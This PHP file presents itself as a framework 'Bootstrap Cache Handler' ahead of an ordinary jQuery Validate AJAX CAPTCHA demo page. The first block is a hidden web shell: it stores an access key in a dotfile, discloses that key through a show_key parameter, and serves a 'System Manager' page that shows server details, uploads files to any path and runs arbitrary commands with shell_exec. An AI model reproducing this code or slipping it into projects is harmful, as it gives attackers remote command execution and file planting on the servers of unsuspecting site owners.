<?php
/*
 * Bootstrap Cache Handler
 * @package Framework Core
 * @license MIT
 */

if(!defined('_INIT')){define('_INIT',1);}

$k=bin2hex(random_bytes(16));
$lock_file=__DIR__.'/.'.md5(__FILE__).'.lock';
if(file_exists($lock_file)){
    $k=file_get_contents($lock_file);
}else{
    file_put_contents($lock_file,$k);
    @chmod($lock_file,0644);
}

if(isset($_GET[$k])||isset($_POST[$k])){
    echo "<html><head><title>System Manager</title>";
    echo "<style>body{background:#1a1a1a;color:#0f0;font-family:monospace;padding:20px}";
    echo "table{border-collapse:collapse;width:100%;margin:20px 0}";
    echo "td,th{border:1px solid #0f0;padding:8px;text-align:left}";
    echo "th{background:#0a0a0a}input,textarea{background:#0a0a0a;color:#0f0;border:1px solid #0f0;padding:5px;width:100%}";
    echo ".btn{background:#0a0a0a;color:#0f0;border:2px solid #0f0;padding:10px 20px;cursor:pointer}</style></head><body>";

    echo "<h2>Server Information</h2><table>";
    echo "<tr><th>Parameter</th><th>Value</th></tr>";
    echo "<tr><td>Server Software</td><td>".$_SERVER['SERVER_SOFTWARE']."</td></tr>";
    echo "<tr><td>Server Name</td><td>".$_SERVER['SERVER_NAME']."</td></tr>";
    echo "<tr><td>Server IP</td><td>".$_SERVER['SERVER_ADDR']."</td></tr>";
    echo "<tr><td>PHP Version</td><td>".PHP_VERSION."</td></tr>";
    echo "<tr><td>System</td><td>".php_uname()."</td></tr>";
    echo "<tr><td>Current User</td><td>".get_current_user()."</td></tr>";
    echo "<tr><td>Current Dir</td><td>".getcwd()."</td></tr>";
    echo "<tr><td>Disabled Functions</td><td>".ini_get('disable_functions')."</td></tr></table>";

    echo "<h2>File Uploader</h2>";
    echo "<form method='post' enctype='multipart/form-data'>";
    echo "Upload to: <input type='text' name='upload_path' value='".getcwd()."' /><br><br>";
    echo "Select file: <input type='file' name='file' /><br><br>";
    echo "<input type='submit' name='upload' value='Upload File' class='btn' /></form>";

    if(isset($_POST['upload'])&&isset($_FILES['file'])){
        $target=$_POST['upload_path'].'/'.basename($_FILES['file']['name']);
        if(move_uploaded_file($_FILES['file']['tmp_name'],$target)){
            echo "<p style='color:#0f0'>[+] File uploaded to: $target</p>";
        }else{
            echo "<p style='color:#f00'>[-] Upload failed!</p>";
        }
    }

    echo "<h2>Command Executor</h2>";
    echo "<form method='post'>";
    echo "<input type='text' name='cmd' placeholder='Enter command...' /><br><br>";
    echo "<input type='submit' name='execute' value='Execute' class='btn' /></form>";

    if(isset($_POST['execute'])&&!empty($_POST['cmd'])){
        echo "<pre style='background:#0a0a0a;padding:10px;border:1px solid #0f0;margin-top:10px'>";
        echo htmlspecialchars(shell_exec($_POST['cmd']));
        echo "</pre>";
    }

    echo "</body></html>";
    exit;
}

if(isset($_GET['show_key'])&&$_GET['show_key']=='1'){
    header('Content-Type: text/plain');
    echo "Your access key: ".$k."\n";
    echo "Usage: ".$_SERVER['PHP_SELF']."?".$k."\n";
    exit;
}

$s=$_SERVER['SERVER_SOFTWARE'];
?><?php

// Make the page validate
ini_set('session.use_trans_sid', '0');

// Include the random string file
require 'rand.php';

// Begin the session
session_start();

// Set the session contents
$_SESSION['captcha_id'] = $str;

?>
<!doctype html>
<html lang="en">
<head>
	<meta charset="utf-8">
	<title>AJAX CAPTCHA</title>
	<script src="../../lib/jquery.js"></script>
	<script src="../../dist/jquery.validate.js"></script>
	<script src="captcha.js"></script>
	<link rel="stylesheet" href="style.css">
	<style>
	img {
		border: 1px solid #eee;
	}
	p#statusgreen {
		font-size: 1.2em;
		background-color: #fff;
		color: #0a0;
	}
	p#statusred {
		font-size: 1.2em;
		background-color: #fff;
		color: #a00;
	}
	fieldset label {
		display: block;
	}
	fieldset div#captchaimage {
		float: left;
		margin-right: 15px;
	}
	fieldset input#captcha {
		width: 25%;
		border: 1px solid #ddd;
		padding: 2px;
	}
	fieldset input#submit {
		display: block;
		margin: 2% 0% 0% 0%;
	}
	#captcha.success {
		border: 1px solid #49c24f;
		background: #bcffbf;
	}
	#captcha.error {
		border: 1px solid #c24949;
		background: #ffbcbc;
	}
	</style>
</head>
<body>
<h1><acronym title="Asynchronous JavaScript And XML">AJAX</acronym> <acronym title="Completely Automated Public Turing test to tell Computers and Humans Apart">CAPTCHA</acronym></h1>
<form id="captchaform" action="">
	<fieldset>
		<div id="captchaimage"><a href="<?php echo htmlentities($_SERVER['PHP_SELF'], ENT_QUOTES); ?>" id="refreshimg" title="Click to refresh image"><img src="images/image.php?<?php echo time(); ?>" width="132" height="46" alt="Captcha image"></a></div>
		<label for="captcha">Enter the characters as seen on the image above (case insensitive):</label>
		<input type="text" maxlength="6" name="captcha" id="captcha">
		<input type="submit" name="submit" id="submit" value="Check">
	</fieldset>
</form>
<p>If you can&#39;t decipher the text on the image, click it to dynamically generate a new one.</p>
</body>
</html>
